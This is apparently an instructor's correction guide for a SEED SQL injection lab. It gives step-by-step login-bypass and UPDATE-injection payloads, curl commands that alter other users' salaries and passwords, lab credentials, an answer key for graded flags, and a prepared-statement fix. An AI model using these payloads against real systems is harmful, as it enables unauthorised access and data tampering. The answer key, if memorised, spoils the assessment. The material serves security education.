# SQL Injection Attack Lab — Detailed Student Correction Guide

This document provides the complete step-by-step correction for all tasks of the **SQL Injection Attack Lab**, including exact commands, payloads, resulting SQL queries, expected outputs, explanations of *why* each attack or defense works, and common mistakes to avoid.

> **Note on Sandbox Flags:** In CyberRangeCZ, the flags for Tasks 1, 2.1, 2.2, 3.1, 3.2, and 3.3 are **unique to your sandbox** (12-character alphanumeric strings, case-sensitive). Your specific flag values will differ from any classmate's.

---

## Lab Environment Summary

| Component | Value |
|---|---|
| Student VM account | `seed` / `dees` |
| Web application URL | `http://www.seed-server.com` (resolved via `/etc/hosts` to `10.9.0.5`) |
| Web container | `www-10.9.0.5` (Apache + PHP) |
| Database container | `mysql-10.9.0.6` (MySQL 8.0.22) |
| MySQL `root` credentials | `root` / `dees` |
| Database & table | `sqllab_users` / `credential` |
| Test accounts | `Alice` (password `seedalice`), `Boby`, `Ryan`, `Samy`, `Ted`, `Admin` |

### Access Verification (`Get Access`)

1. Connect to the `seed` VM (GUI or SSH as `seed` / `dees`).
2. Verify both Docker containers are up and the web server responds:
   ```bash
   cd ~/Labsetup
   docker-compose ps
   curl -I http://www.seed-server.com
   ```
3. Submit the passkey **`start`**.

---

## Task 1 — Get Familiar with SQL Statements (15 pts)

### Goal
Connect directly to the MySQL container, inspect the `sqllab_users` database, and query Alice's record to retrieve her `NickName` (the flag).

### Step-by-Step Solution

1. Open an interactive MySQL shell inside the `mysql-10.9.0.6` container:
   ```bash
   docker exec -it mysql-10.9.0.6 mysql -u root -pdees
   ```
2. Select the database and inspect its structure:
   ```sql
   USE sqllab_users;
   SHOW TABLES;
   DESCRIBE credential;
   ```
   `DESCRIBE credential;` shows the 11 columns: `ID`, `Name`, `EID`, `Salary`, `birth`, `SSN`, `PhoneNumber`, `Address`, `Email`, `NickName`, `Password`.
3. Query only Alice's row using a `WHERE` filter:
   ```sql
   SELECT * FROM credential WHERE Name='Alice';
   ```
   (Or specifically `SELECT NickName FROM credential WHERE Name='Alice';`.)
4. Copy the 12-character string in the **`NickName`** column and submit it as the flag for Task 1.

### Explanation
- `USE sqllab_users;` sets the active schema.
- `WHERE Name='Alice'` restricts the result set to the row whose `Name` column matches `'Alice'` (string literals in SQL require single quotes).

---

## Task 2.1 — SQL Injection on `SELECT` via Webpage (25 pts)

### Goal
Log in as `Admin` on `http://www.seed-server.com` without knowing the administrator's password, then read **Admin's `NickName`** from the returned table.

### Vulnerable Code (`unsafe_home.php`)
```php
$input_uname = $_GET['username'];
$input_pwd   = $_GET['Password'];
$hashed_pwd  = sha1($input_pwd);

$sql = "SELECT id, name, eid, salary, birth, ssn, phoneNumber, address, email, nickname, Password
        FROM credential
        WHERE name= '$input_uname' and Password='$hashed_pwd'";
```

### Why Password Injection Does Not Work
`unsafe_home.php` immediately hashes `$input_pwd` with `sha1()`. Whatever characters you type into the **Password** box (`'`, `--`, `#`, `or 1=1`) are turned into a 40-character hexadecimal SHA-1 digest before entering the SQL string, so they can never break out of `'...'`.

Only `$input_uname` (**Username**) is concatenated raw into the SQL query.

### Step-by-Step Solution

1. Open `http://www.seed-server.com` in the browser.
2. Fill in the login form:
   - **Username:** `admin' -- -` (or `admin' #`)
   - **Password:** `anything` (for example `123`)
3. Submit the form.

### Resulting SQL Query
With Username = `admin' -- -`:
```sql
SELECT id, name, eid, salary, birth, ssn, phoneNumber, address, email, nickname, Password
FROM credential
WHERE name= 'admin' -- -' and Password='40bd001563085fc35165329ea1ff5c5ecbdbbeef'
```
- The single quote `'` closes `'admin'`.
- `-- ` (two dashes **followed by a space**) starts a MySQL comment, causing MySQL to ignore `' and Password='...'` completely. (The extra `-` in `-- -` prevents browsers or form trimmers from stripping the trailing space after `--`.)
- Alternatively, `#` starts a MySQL comment without requiring a trailing space.

### Reading the Flag
Because `Name` matches `'Admin'` (MySQL string comparison is case-insensitive with the default `latin1_swedish_ci` collation), `unsafe_home.php` enters the Admin branch and prints a table of **all 6 employees**:
- Row 1 (top): `Alice`
- Row 6 (bottom): `Admin`

Read the **Nickname** column of the **Admin** row (bottom row) and submit it as the flag.

### Common Mistake
- Using `' or 1=1 #` in **Username**: this matches *all* 6 rows, and `unsafe_home.php` checks `$json_a[0]['name']` (the first returned row, which is `Alice`). You end up logged in as Alice instead of Admin.

---

## Task 2.2 — SQL Injection from the Command Line with `curl` (25 pts)

### Goal
Reproduce the Task 2.1 login bypass from the terminal using `curl` (sending HTTP GET directly to `unsafe_home.php`) and read **Admin's `Email`**.

### Key Rules for `curl`
1. **Single-quote the entire URL** so bash does not interpret `&` as running a command in the background.
2. **URL-encode special characters** inside the payload because `curl` does not encode spaces, quotes, or `#` automatically:
   - `'` -> `%27`
   - space -> `%20`
   - `#` -> `%23`
   *(Note: a raw `#` in `curl` is treated as a client-side URL fragment and never sent to Apache!)*

### Step-by-Step Solution

Run either of these commands in your terminal:
```bash
curl 'http://www.seed-server.com/unsafe_home.php?username=admin%27%20--%20-&Password=11'
```
Or using `#` (`%23`):
```bash
curl 'http://www.seed-server.com/unsafe_home.php?username=admin%27%20%23&Password=11'
```

To print Admin's row cleanly from the HTML output:
```bash
curl -s 'http://www.seed-server.com/unsafe_home.php?username=admin%27%20--%20-&Password=11' | grep -A 8 "Admin"
```

Read the **Email** cell from Admin's `<tr>` row (the 7th `<td>` after `<th> Admin</th>`, right after `Nickname`) and submit it as the flag.

---

## Task 2.3 — Appending a Second SQL Statement (20 pts)

### Goal
Test whether stacked queries (two statements separated by `;`) work on this login query, observe what happens, and identify the countermeasure.

### Step-by-Step Test

1. Try injecting a semicolon `;` followed by an `UPDATE` statement into **Username**:
   - In browser Username: `x'; UPDATE credential SET Salary=1 WHERE Name='Boby'; -- -`
   - Or with `curl`:
     ```bash
     curl 'http://www.seed-server.com/unsafe_home.php?username=x%27%3B%20UPDATE%20credential%20SET%20Salary%3D1%20WHERE%20Name%3D%27Boby%27%3B%20--%20-&Password=11'
     ```
2. Observe the output: `unsafe_home.php` fails with a SQL syntax error:
   > `There was an error running the query [You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near 'UPDATE credential SET Salary=1 WHERE Name='Boby'; -- -' and Password=...' at line 3]`
3. Verify in MySQL (`SELECT Name, Salary FROM credential WHERE Name='Boby';`) that Boby's salary is still `30000`.

### Explanation
- PHP's `unsafe_home.php` uses `$conn->query($sql)` (`mysqli::query()`).
- By design, **`mysqli::query()` only executes a single SQL statement per call**. When `;` is followed by another statement, MySQL rejects it as a syntax error inside the first statement rather than executing two queries.
- Running multiple semicolon-separated statements in PHP requires explicitly calling `mysqli::multi_query()`.
- Submit **`multi-query disabled`** as the answer.

---

## Task 3.1 — Modify Your Own Salary via `UPDATE` Injection (30 pts)

### Goal
Log in as Alice, abuse the unsanitized **Edit Profile** query to change Alice's own `Salary` (to any value other than `20000`), and retrieve the flag revealed in Alice's **SSN** column.

### Vulnerable Code (`unsafe_edit_backend.php`)
When the **Password** field is left empty, `unsafe_edit_backend.php` runs:
```php
$sql = "UPDATE credential SET nickname='$input_nickname',email='$input_email',address='$input_address',PhoneNumber='$input_phonenumber' where ID=$id;";
```
When **Password** is non-empty, it runs:
```php
$hashed_pwd = sha1($input_pwd);
$_SESSION['pwd'] = $hashed_pwd;
$sql = "UPDATE credential SET nickname='$input_nickname',email='$input_email',address='$input_address',Password='$hashed_pwd',PhoneNumber='$input_phonenumber' where ID=$id;";
```

### Step-by-Step Solution

1. Log in on `http://www.seed-server.com` as **Alice** with password **`seedalice`**.
2. Click **Edit Profile** in the top navigation bar.
3. In the **NickName** field, enter:
   ```text
   x', Salary='999999
   ```
   *(Important: do **not** add a closing `'` after `999999` — PHP automatically closes it with the `'` right after `$input_nickname`!)*
4. Leave the other fields as they are (leave **Password** empty) and click **Save**.

### Resulting SQL Query
```sql
UPDATE credential SET nickname='x', Salary='999999',email='',address='',PhoneNumber='' where ID=1;
```
- `nickname` is set to `'x'`.
- `Salary` is set to `999999` (MySQL casts `'999999'` to integer for the `INT(9)` column).
- `WHERE ID=1` still restricts the change to Alice's row.

### Reading the Flag
Clicking **Save** redirects straight to Alice's profile page (`unsafe_home.php`). Confirm that **Salary** now shows `999999`, and read the 12-character flag that now appears in Alice's **SSN** row (planted automatically by the MySQL `BEFORE UPDATE` trigger when `Alice.Salary` changed).

---

## Task 3.2 — Modify Boby's Salary via `UPDATE` Injection (25 pts)

### Goal
Modify **Boby's** `Salary` (not Alice's) to any different value from Alice's Edit-Profile page, then read the flag revealed in Boby's **SSN** column.

### Why Field Placement and Commenting Matter
- You are logged in as Alice (`$id = 1`), so `unsafe_edit_backend.php` appends `where ID=1;` at the end.
- Because `mysqli::query()` blocks `;` (Task 2.3), you **cannot** append a second `UPDATE` query. Instead, you must inject your own `WHERE Name='Boby'` inside the *same* `UPDATE` statement and comment out `where ID=1;`.
- Inject the `WHERE` override into **PhoneNumber** — it is the very last field right before `where ID=$id;`, so commenting from `PhoneNumber` does not break the SQL syntax of any remaining column assignments.

### Step-by-Step Solution

1. While logged in as Alice, open **Edit Profile**.
2. Fill in:
   - **NickName:** `x', Salary='1` (replace anything already in the box; you may use any salary different from `30000`)
   - **Phone Number:** `x' WHERE Name='Boby' -- -` (with **no** semicolon `;`)
   - Leave **Password** empty.
3. Click **Save**.

### Resulting SQL Query
```sql
UPDATE credential SET nickname='x', Salary='1',email='',address='',PhoneNumber='x' WHERE Name='Boby' -- -' where ID=1;
```
MySQL sets `nickname='x'`, `Salary=1`, `PhoneNumber='x'` strictly on the row `WHERE Name='Boby'`, ignoring `' where ID=1;`.

> **Warning:** Never omit the `WHERE` clause when doing an `UPDATE` injection — without `WHERE`, MySQL updates **every employee in the table**!

### Reading the Flag
Alice's own profile page does not display Boby's row, so read Boby's **SSN** column using either:
- **MySQL container (Task 1):**
  ```bash
  docker exec -it mysql-10.9.0.6 mysql -u root -pdees sqllab_users -e "SELECT Name, Salary, SSN FROM credential WHERE Name='Boby';"
  ```
- **Admin view (Task 2.1):** Log out, log in with Username `admin' -- -`, and read **SSN** in **Boby's** row.

Submit Boby's new **SSN** value as the flag.

---

## Task 3.3 — Modify Boby's Password via `UPDATE` Injection (30 pts)

### Goal
Change **Boby's** `Password` to any new password, log in as Boby with that new password, and read the flag revealed in Boby's **`Birth`** column.

### Why `PhoneNumber` Is Required Here
Look at the column order when **Password** is filled in (`unsafe_edit_backend.php` line 51):
```sql
UPDATE credential SET nickname='$input_nickname',email='$input_email',address='$input_address',Password='$hashed_pwd',PhoneNumber='$input_phonenumber' where ID=$id;
```
1. `unsafe_edit_backend.php` hashes `$input_pwd` using `sha1()` automatically before inserting `$hashed_pwd` into the query.
2. Because `Password` comes **after** `NickName`, `Email`, and `Address`, putting a `-- -` or `#` comment in any of those earlier fields would comment out `Password='$hashed_pwd'`!
3. Therefore, the `WHERE Name='Boby' -- -` redirect **must** be placed in **PhoneNumber**, which comes *after* `Password`.

### Step-by-Step Solution

1. Log in as **Alice** (`seedalice`) and open **Edit Profile**.
2. Fill in:
   - **NickName:** `Alice` (or leave clean text like `x` — do not leave any unclosed quotes)
   - **Phone Number:** `x' WHERE Name='Boby' -- -`
   - **Password:** `newpass123` (any new password you choose)
3. Click **Save**.

*(Alternative manual hash method: compute SHA-1 without a trailing newline via `printf %s 'newpass123' | sha1sum`, leave the Password box blank, and inject `x', Password='<40-char-sha1>` in NickName together with `x' WHERE Name='Boby' -- -` in PhoneNumber.)*

### Resulting SQL Query
```sql
UPDATE credential SET nickname='x',email='',address='',Password='<sha1_of_newpass123>',PhoneNumber='x' WHERE Name='Boby' -- -' where ID=1;
```

### Confirming & Reading the Flag
1. When `unsafe_edit_backend.php` saves the form, it sets `$_SESSION['pwd']` to the new password hash while `$_SESSION['name']` is still `Alice`, so the automatic redirect to `unsafe_home.php` shows an authentication error (`The account information your provide does not exist.`). That is expected — click **Go back**.
2. On the login page, log in as **`Boby`** with **`newpass123`**.
3. Login succeeds and opens **Boby Profile**. Read the 12-character flag displayed in Boby's **`Birth`** row (planted automatically by the MySQL trigger when `Boby.Password` changed) and submit it.

---

## Task 4 — Countermeasure: Prepared Statement (30 pts)

### Goal
Fix the SQL injection vulnerability in `defense/unsafe.php` using MySQLi prepared statements, verify legitimate logins still work while SQL injection fails, and submit the message shown on a failed login.

### Why Prepared Statements Prevent SQL Injection
String concatenation mixes **SQL syntax** and **user input** into one string before sending it to MySQL, letting an attacker's quotes and `--` alter the query structure.

Prepared statements separate the two phases:
1. **`prepare()`** sends the SQL template with `?` placeholders to MySQL, which parses and compiles the query structure *first*.
2. **`bind_param()` + `execute()`** transmit the user inputs strictly as typed **data values**, never as executable SQL syntax. A payload like `admin' -- -` is matched literally against the `Name` column (no user is named `"admin' -- -"`), so the query returns 0 rows.

### Where to Edit `unsafe.php`
In `docker-compose.yml`, `./image_www` is copied into the container image at build time (not bind-mounted). You have two options:
- **Option A (fastest — inside the running container):**
  ```bash
  docker exec -it www-10.9.0.5 nano /var/www/SQL_Injection/defense/unsafe.php
  ```
- **Option B (on the host, followed by rebuild):** edit `~/Labsetup/image_www/Code/defense/unsafe.php`, then run `cd ~/Labsetup && docker-compose up -d --build`.

### Vulnerable Original (`defense/unsafe.php`)
```php
// do the query
$result = $conn->query("SELECT id, name, eid, salary, ssn
                        FROM credential
                        WHERE name= '$input_uname' and Password= '$hashed_pwd'");
if ($result->num_rows > 0) {
  // only take the first row 
  $firstrow = $result->fetch_assoc();
  $id     = $firstrow["id"];
  $name   = $firstrow["name"];
  $eid    = $firstrow["eid"];
  $salary = $firstrow["salary"];
  $ssn    = $firstrow["ssn"];
}
```

### Fixed Code (`defense/unsafe.php`)
Replace lines 24–36 with:
```php
// do the query using a prepared statement
$stmt = $conn->prepare("SELECT id, name, eid, salary, ssn
                        FROM credential
                        WHERE name = ? and Password = ?");
$stmt->bind_param("ss", $input_uname, $hashed_pwd);
$stmt->execute();
$result = $stmt->get_result();

if ($result->num_rows > 0) {
  // only take the first row
  $firstrow = $result->fetch_assoc();
  $id     = $firstrow["id"];
  $name   = $firstrow["name"];
  $eid    = $firstrow["eid"];
  $salary = $firstrow["salary"];
  $ssn    = $firstrow["ssn"];
}
$stmt->close();
```
*(If using Option A inside the running container, restart Apache afterwards so PHP picks up the file immediately — though for standard PHP without opcache restart it's still good practice as instructed:)*
```bash
docker exec www-10.9.0.5 service apache2 restart
```

### Verification
Open `http://www.seed-server.com/defense/`:
1. **Legitimate login test:** Username `Alice`, Password `seedalice` -> displays Alice's `ID`, `Name`, `EID`, `Salary`, and `Social Security Number`.
2. **SQL injection test:** Username `admin' -- -`, Password `123` -> login fails and `getinfo.php` displays:
   ```text
   No matching account found.
   ```
3. Submit **`No matching account found.`** as the flag for Task 4.

---

## Summary of Answers

| Level | Flag / Expected Answer |
|---|---|
| Get Access | `start` |
| Task 1 | `<Alice's NickName from MySQL>` (per-sandbox 12-char flag) |
| Task 2.1 | `<Admin's NickName via webpage SQLi>` (per-sandbox 12-char flag) |
| Task 2.2 | `<Admin's Email via curl SQLi>` (per-sandbox 12-char flag) |
| Task 2.3 | `multi-query disabled` |
| Task 3.1 | `<Alice's SSN revealed after Salary UPDATE injection>` (per-sandbox 12-char flag) |
| Task 3.2 | `<Boby's SSN revealed after Salary UPDATE injection>` (per-sandbox 12-char flag) |
| Task 3.3 | `<Boby's Birth revealed after Password UPDATE injection>` (per-sandbox 12-char flag) |
| Task 4 | `No matching account found.` |
